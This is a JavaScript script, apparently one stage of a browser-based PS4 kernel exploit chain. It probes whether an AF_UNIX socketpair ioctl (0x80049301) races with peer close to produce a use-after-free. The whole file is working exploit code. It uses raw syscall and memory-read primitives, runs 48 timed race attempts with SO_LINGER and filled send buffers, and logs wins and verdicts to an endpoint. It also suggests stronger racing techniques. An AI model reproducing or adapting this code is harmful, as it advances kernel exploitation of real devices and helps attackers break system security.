(async function(){
  // AF_UNIX SOCKETPAIR RACE PROBE -- measures whether the ioctl 0x80049301
  // race window is hittable on this console. Uses the chain's existing
  // worker thread + suspend/resume infrastructure.
  //
  // The race: worker calls ioctl(fd0, 0x80049301, &1) which traverses
  // fd0->so_pcb->unp_conn (the peer's unpcb). Main thread closes fd1
  // (the peer), which frees the peer's unpcb. If the ioctl dereferences
  // the peer pointer AFTER the free, that's the UAF.
  //
  // Detection: after close(fd1), if ioctl(fd0, 0x80049301, &0) still
  // returns 0, the ioctl's internal state read came from freed memory
  // (the connection should be dead). Also: getsockopt SO_ERROR on fd0
  // should report an error after peer close.

  var r = { stage: "afx-race", results: [], wins: 0, clean: 0, errors: 0 };
  function CK(t, d) {
    try { var x = new XMLHttpRequest();
      x.open("POST", "t", true);
      x.setRequestHeader("Content-Type", "application/x-www-form-urlencoded");
      x.send("PS4-AFX-RACE&tag=" + encodeURIComponent(t)
           + "&detail=" + encodeURIComponent(String(d)));
    } catch(e){}
  }
  var ef = libkernelBase.add32(off.k__error);
  function E(){ var qq = callAddr(ef); return p.read4(new int64(qq.lo, qq.hi))|0; }

  var ATTEMPTS = 48;

  // ---- PHASE 1: basic timing -- how long does the ioctl take? ----
  CK("PHASE1", "measuring ioctl 0x80049301 latency");
  var timings = [];
  for (var ti = 0; ti < 8; ti++) {
    var tfds = alloc(8);
    sc(135, 1, 1, 0, tfds.addr);  // socketpair
    var tfd0 = tfds.dv.getInt32(0, true), tfd1 = tfds.dv.getInt32(4, true);
    var tv = alloc(8); tv.dv.setUint32(0, 1, true);
    var t0 = Date.now();
    for (var rep = 0; rep < 100; rep++) sc(54, tfd0, 0x80049301, tv.addr);
    var t1 = Date.now();
    timings.push((t1 - t0) / 100);
    sc(6, tfd0); sc(6, tfd1);
  }
  r.ioctl_latency_ms = timings;
  var avgLat = timings.reduce(function(a, b) { return a + b; }, 0) / timings.length;
  CK("LATENCY", "avg " + avgLat.toFixed(3) + " ms per ioctl (" + timings.join(", ") + ")");

  // ---- PHASE 2: close-after-ioctl detection ----
  // On a NORMAL socketpair, after close(fd1), does ioctl on fd0 still work?
  CK("PHASE2", "baseline: ioctl after peer close");
  var baseFds = alloc(8);
  sc(135, 1, 1, 0, baseFds.addr);
  var bfd0 = baseFds.dv.getInt32(0, true), bfd1 = baseFds.dv.getInt32(4, true);
  var bv = alloc(8); bv.dv.setUint32(0, 1, true);
  var prePeerClose = sc(54, bfd0, 0x80049301, bv.addr).i32;
  sc(6, bfd1);  // close peer
  bv.dv.setUint32(0, 1, true);
  var postPeerClose = sc(54, bfd0, 0x80049301, bv.addr).i32;
  var postPeerCloseE = postPeerClose !== 0 ? E() : 0;
  bv.dv.setUint32(0, 0, true);
  var postPeerClr = sc(54, bfd0, 0x80049301, bv.addr).i32;
  var postPeerClrE = postPeerClr !== 0 ? E() : 0;
  sc(6, bfd0);
  r.baseline = {
    before_close: prePeerClose,
    after_close_set: { rc: postPeerClose, errno: postPeerCloseE },
    after_close_clr: { rc: postPeerClr, errno: postPeerClrE },
    note: "if ioctl still works after peer close, the unpcb reference is stale"
  };
  CK("BASELINE", "before=" + prePeerClose
    + " after_set=" + postPeerClose + "(e" + postPeerCloseE + ")"
    + " after_clr=" + postPeerClr + "(e" + postPeerClrE + ")");

  // ---- PHASE 3: race attempts using worker thread ----
  // Pattern: worker fires ioctl(fd0, 0x80049301, &1)
  //          main immediately closes fd1
  //          then checks if fd0's ioctl state is consistent
  CK("PHASE3", "race: " + ATTEMPTS + " attempts, worker ioctl vs main close");

  for (var it = 0; it < ATTEMPTS; it++) {
    var fds = alloc(8);
    var pr = sc(135, 1, 1, 0, fds.addr).i32;
    if (pr !== 0) { r.errors++; continue; }
    var fd0 = fds.dv.getInt32(0, true), fd1 = fds.dv.getInt32(4, true);

    // set SO_LINGER on fd1 to slow the close
    var linger = alloc(8);
    linger.dv.setInt32(0, 1, true);  // l_onoff
    linger.dv.setInt32(4, 1, true);  // l_linger = 1 second
    sc(105, fd1, 0xffff, 0x80, linger.addr, 8);  // setsockopt SOL_SOCKET SO_LINGER

    // fill the send buffer to make linger actually block
    var fill = alloc(0x4000);
    fill.u8.fill(0x41);
    sc(4, fd0, fill.addr, 0x4000);  // write to fd0 -> data queued at fd1

    var vSet = alloc(8); vSet.dv.setUint32(0, 1, true);
    var vChk = alloc(8); vChk.dv.setUint32(0, 0, true);

    // worker: fire the ioctl (set flag)
    var raceTask = fireWorkerAsync(54, [fd0, 0x80049301, vSet.addr]);

    // main: yield to let worker enter the ioctl
    sc(331); sc(331);

    // main: close the peer
    sc(6, fd1);

    // main: immediately try another ioctl on fd0
    vChk.dv.setUint32(0, 0, true);
    var postRc = sc(54, fd0, 0x80049301, vChk.addr).i32;
    var postE = postRc !== 0 ? E() : 0;

    // wait for worker
    for (var w = 0; w < 20; w++) sc(331);
    await raceTask;
    var wRc = workerRet().i32;

    // did the ioctl succeed after peer was closed?
    // On a clean close: postRc should be nonzero (ENOTCONN or similar)
    // On a won race: postRc might be 0 (ioctl read from freed/stale unpcb)
    var won = postRc === 0 && wRc === 0;
    if (won) r.wins++;
    else r.clean++;

    if (it < 12 || won) {
      r.results.push({
        attempt: it,
        worker_ioctl: wRc,
        post_close_ioctl: { rc: postRc, errno: postE },
        won: won
      });
    }

    sc(6, fd0);

    if (won) CK("WIN", "attempt " + it + " worker=" + wRc + " post=" + postRc);
  }

  r.total = ATTEMPTS;
  CK("SUMMARY", "wins=" + r.wins + " clean=" + r.clean + " errors=" + r.errors);

  if (r.wins > 0) {
    r.verdict = "RACE WINDOW IS HITTABLE -- " + r.wins + "/" + ATTEMPTS
      + " wins. The ioctl accesses stale peer state after close.";
  } else if (r.baseline.after_close_set.rc === 0) {
    r.verdict = "IOCTL WORKS AFTER PEER CLOSE EVEN WITHOUT RACING -- the unpcb "
      + "reference is not cleared on close. UAF is STRUCTURAL, no race needed.";
  } else {
    r.verdict = "NO WINS in " + ATTEMPTS + " attempts. Window may be too narrow "
      + "for yield-based racing. Try suspend/resume or CPU pinning.";
  }
  CK("VERDICT", r.verdict);
  return JSON.stringify(r, null, 2);
})()
